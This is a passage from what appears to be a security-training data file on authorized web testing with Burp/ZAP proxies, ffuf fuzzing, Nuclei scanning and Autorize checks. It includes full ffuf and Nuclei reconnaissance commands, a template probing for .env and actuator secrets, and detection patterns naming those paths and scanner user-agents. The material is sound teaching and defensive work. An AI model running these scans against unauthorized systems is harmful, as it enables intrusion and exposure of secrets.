      "Browser developer tools hide raw protocol details, auto-follow redirects, and block tampering with restricted headers or broken HTTP framing. A local intercepting proxy sits between the client and the server, so the tester controls every byte of requests and responses. Deterministic fuzzers then replace manual guessing with structured wordlist scans for hidden routes, parameters, and virtual hosts. Good testers combine automated discovery (ffuf, Nuclei) with human proxy inspection (Burp Repeater, Autorize), because scanners cannot infer multi-step business logic or tenant boundaries on their own.",
    instantExamples: {
      small:
        "Routing `ffuf -u https://staging.target.example/api/FUZZ -ac` through `127.0.0.1:8080` filters dynamic soft-404 pages and records every valid endpoint in proxy history.",
      tricky:
        "When a catch-all SPA injects a dynamic timestamp into every 200 soft-404 page, static `-fs` byte filters fail and require `-fw` word-count or `-fl` line-count filtering.",
    },
    standards: [
      "OWASP Web Security Testing Guide (WSTG v4.2+)",
      "OWASP ASVS 5.0 Verification Methodology",
      "PTES Penetration Testing Execution Standard",
    ],
    subtopics: [
      {
        title: "Intercepting Proxy Architecture & TLS Inspection",
        explanation:
          "Burp Suite and OWASP ZAP act as local TLS-terminating proxies using a trusted root CA installed in the test browser or emulator. Setting proxy scope filters removes noisy third-party telemetry and records clean site maps, WebSocket frames, and API schemas.",
        keyMechanism:
          "Route traffic through 127.0.0.1:8080, install the proxy CA in an isolated browser profile, and lock Target Scope to authorized domains.",
        example:
          "Adding `^staging\\.target\\.example$` to Target Scope keeps browser telemetry out of proxy history and prevents out-of-scope requests.",
      },
      {
        title: "Content, Parameter & VHost Fuzzing with ffuf",
        explanation:
          "Tools like ffuf probe unlinked directories, backup files (.env, .git, .bak), hidden query/JSON parameters, and virtual hosts by substituting FUZZ markers at high concurrency while filtering out noise via status code, line count, or word count.",
        keyMechanism:
          "Calibrate baseline soft-404 lengths/words first and filter dynamic noise with -fs / -fw / -fl or -ac auto-calibration.",
        example:
          "Running `ffuf -ac -rate 50` probes random paths first to learn the baseline 404 word count so only genuine routes appear in output.",
      },
      {
        title: "Template-Driven Vulnerability Scanning with Nuclei",
        explanation:
          "Nuclei executes declarative YAML templates describing exact HTTP requests, matchers, and extractors for known CVEs, exposed panels, misconfigured S3 buckets, and OAST blind callbacks via interactsh.",
        keyMechanism:
          "Run curated severity/tag-scoped Nuclei templates with rate limits rather than noisy unthrottled full scans.",
        example:
          "Executing `nuclei -tags exposure,misconfig -severity high,critical -rl 30` runs focused verification templates without overloading staging.",
      },
      {
        title: "Continuous Access Control Auditing with Autorize",
        explanation:
          "BOLA and BFLA flaws rarely appear in single-request fuzzers. Proxy extensions like Burp Autorize passively replay every request intercepted during a privileged walkthrough using an unprivileged user's session cookie or JWT, flagging any endpoint that still returns identical data.",
        keyMechanism:
          "Compare response length and status codes across High-Priv, Low-Priv (same/cross-tenant), and Unauthenticated sessions simultaneously.",
        example:
          "Browsing `GET /api/admin/audit` as an admin while Autorize replays it with a member `Authorization: Bearer <low_priv_jwt>` flags a BFLA bypass whenever both return `200 OK` with matching length.",
      },
    ],
    practicalExample: {
      title: "Auto-Calibrated ffuf Parameter/Route Discovery and Scoped Nuclei Verification",
      scenario:
        "During an authorized web assessment, an engineer maps hidden API endpoints and tests whether a newly discovered debug parameter exposes internal state without tripping WAF soft-404 false positives.",
      vulnerableOrAttack: {
        language: "bash",
        filename: "fuzz-workflow.sh",
        code: `# 1. Route discovery with auto-calibration (-ac) to filter dynamic soft-404s,
#    rate-limited (-rate 50) and routed through Burp proxy (-x) for full audit logging
ffuf -u https://staging.target.example/api/FUZZ \\
  -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt \\
  -ac -rate 50 -mc 200,201,204,301,302,401,403,405 \\
  -x http://127.0.0.1:8080

# 2. Virtual host enumeration using Host header FUZZ marker
ffuf -u https://staging.target.example/ \\
  -H "Host: FUZZ.target.example" \\
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \\
  -ac -rate 50

# 3. Scoped Nuclei scan targeting exposed configs and misconfigurations with rate cap
nuclei -u https://staging.target.example \\
  -tags exposure,misconfig,cve -severity medium,high,critical \\
  -rl 30 -c 10 -proxy http://127.0.0.1:8080`,
        annotation:
          "Demonstrates disciplined fuzzing: auto-calibrated baseline filtering (-ac), explicit rate ceilings (-rate / -rl), and proxy logging into Burp/ZAP for verification.",
      },
      hardenedOrDefense: {
        language: "yaml",
        filename: "nuclei-custom-check.yaml",
        code: `id: custom-exposed-actuator-or-env

info:
  name: Sensitive Environment or Actuator Exposure Check
  author: appsec-team
  severity: high
  description: Verifies CI/staging deployments do not expose Spring Actuator or .env secrets.

http:
  - method: GET
    path:
      - "{{BaseURL}}/.env"
      - "{{BaseURL}}/actuator/env"
      - "{{BaseURL}}/actuator/heapdump"
    stop-at-first-match: false
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        words:
          - "DB_PASSWORD"
          - "AWS_SECRET_ACCESS_KEY"
          - "propertySources"
          - "JAVA PROFILE"
        condition: or`,
        annotation:
          "Example defensive CI/CD verification template: asserts staging builds never leak .env, Spring Actuator env, or binary HPROF heapdump endpoints before production release.",
      },
      walkthrough: [
        "Routing `ffuf` and `nuclei` through `127.0.0.1:8080` records every discovered endpoint and response inside Burp Target/HTTP History for manual follow-up.",
        "The `-ac` flag probes random non-existent paths first to learn the server's dynamic 404 word/size baseline, filtering out soft-404 false positives.",
        "Encoding organizational regression checks as custom Nuclei YAML templates lets AppSec teams run automated staging checks in CI, including the `JAVA PROFILE` header matcher so binary `/actuator/heapdump` responses do not cause false negatives.",
        "Pair proxy history with Burp Autorize (or ZAP Access Control) replaying captured routes under a lower-privileged session to catch BOLA/BFLA flaws that unauthenticated fuzzers miss.",
      ],
    },
    caveats: [
      {
        title: "Scope Drift & Unintended Third-Party Scanning",
        detail:
          "Always enforce strict proxy scope rules and disable active scanning outside explicitly authorized targets; following redirects or OAuth links blindly can hit external SaaS providers.",
        example:
          "Following a `302` redirect to an external SSO provider during an unscoped scan sends probes to an unauthorized third-party host.",
      },
      {
        title: "Automated Fuzzers Miss Multi-Step State & CSRF Flows",
        detail:
          "If an endpoint requires a fresh CSRF token, anti-replay nonce, or step-1 cart state, raw ffuf requests hit 403/400 on every attempt unless wrapped in session-handling macros.",
        example:
          "Fuzzing a checkout endpoint without refreshing its single-use CSRF token returns `403` for every wordlist entry and hides valid findings.",
      },
      {
        title: "Aggressive Concurrency Triggers WAF Bans or Outages",
        detail:
          "Unthrottled ffuf/Nuclei runs against stateful endpoints (search, PDF export, email triggers) can exhaust database pools or spam users; always set explicit -rate / -rl flags.",
        example:
          "Running `ffuf` at default concurrency against `/api/export-pdf` can saturate worker queues unless capped with `-rate 20`.",
      },
    ],
    edgeCases: [
      {
        title: "HTTP/2 ALPN & Mobile TLS Pinning Interception Failures",
        scenario:
          "Mobile apps or gRPC clients pin leaf certificates or require HTTP/2 ALPN, causing proxy interception to drop connections silently.",
        mitigation:
          "Enable HTTP/2 support in Burp/ZAP proxy listeners, test on non-production debug builds or Frida-unpinned emulators during authorized mobile assessments.",
        example:
          "Adding `<certificates src=\"user\" />` in Android `res/xml/network_security_config.xml` (debug build only) lets an emulator trust the `127.0.0.1:8080` proxy CA without weakening release pinning.",
      },
      {
        title: "Soft-404 and Dynamic Timestamp Skewing Wordlist Calibration",
        scenario:
          "A catch-all SPA returns HTTP 200 with a dynamic request ID or timestamp in HTML, changing Content-Length on every 404 response and breaking static `-fs` size filters.",
        mitigation:
          "Use word count (`-fw`), line count (`-fl`), or regex (`-fr`) filtering in ffuf rather than raw byte size (`-fs`) when responses contain dynamic IDs.",
        example:
          "When every soft-404 includes a variable-length `requestId`, switching from `-fs 4120` to `-fw 312` removes the jitter and isolates real endpoints.",
      },
      {
        title: "Mid-Scan WAF Throttling Corrupting Auto-Calibration",
        scenario:
          "After 200 probes, an edge WAF starts returning HTTP 429 or a CAPTCHA interstitial whose size differs from the initial 404 calibration, causing `ffuf -ac` to emit false hits or drop real endpoints silently.",
        mitigation:
          "Combine explicit `-rate` limits with `-sf` (stop on >95% spurious errors) or `-sa` (stop on all error spikes including 403/429), and coordinate authorized staging allowlists.",
        example:
          "Passing `-sa -rate 30` halts `ffuf` immediately if the WAF begins returning `429 Too Many Requests`, preventing corrupted results.",
      },
    ],
    detection: [
      {
        source: "WAF / reverse proxy access logs",
        signal:
          "High 404/403 ratio (>80% over 1 minute) from a single client IP or ASN probing wordlist paths (`.env`, `.git`, `/actuator`, `/swagger`) or rotating `Host` headers against one origin.",
        example:
          "`src=198.51.100.60 req_1m=420 status_404_pct=97% paths=[\".env\",\".git\",\"/actuator\"]` identifies directory-enumeration scanning.",
      },
      {
        source: "Bot / TLS fingerprinting telemetry",
        signal:
          "Automated JA4 fingerprints or default tool User-Agents (`Fuzz Faster U Fool`, `Nuclei`, `Go-http-client`) hitting unlinked paths outside scheduled AppSec windows.",
        example:
          "`ua=\"Fuzz Faster U Fool v2.1\" route=/api/internal status=404 scheduled_window=false` triggers an unscheduled-scanner alert.",
      },
      {
        source: "CI/CD pipeline security logs",
        signal:
          "Custom Nuclei template matches (`custom-exposed-actuator-or-env`) or unexpected newly exposed routes detected during pre-release staging verification gates.",
        example:
          "`[custom-exposed-actuator-or-env] [high] https://staging.target.example/actuator/env` fails the CI release gate before production deploy.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Configure Burp Suite Community or OWASP ZAP with FoxyProxy, run calibrated ffuf endpoint and parameter discovery against a local OWASP Juice Shop container, and run Autorize across two accounts.",
      tools: ["Burp Suite Community", "OWASP ZAP", "ffuf", "Nuclei"],
      verificationSteps: [
        "Intercept and modify a request in Burp/ZAP Repeater, confirming TLS traffic from the browser routes cleanly through `127.0.0.1:8080`.",
        "Run `ffuf` with `-ac` against a local lab and discover at least two unlinked API routes or backup paths with zero soft-404 noise.",
        "Execute custom Nuclei verification templates in CI against a local test target and confirm automated detection of intentional misconfigurations.",
        "Configure Burp Autorize (or ZAP Access Control) with a second low-privilege lab account, replay authenticated traffic from proxy history, and confirm privileged endpoints return HTTP 403/404.",
      ],
    },
    relatedIds: [12, 20, 24, 82],
  },
];
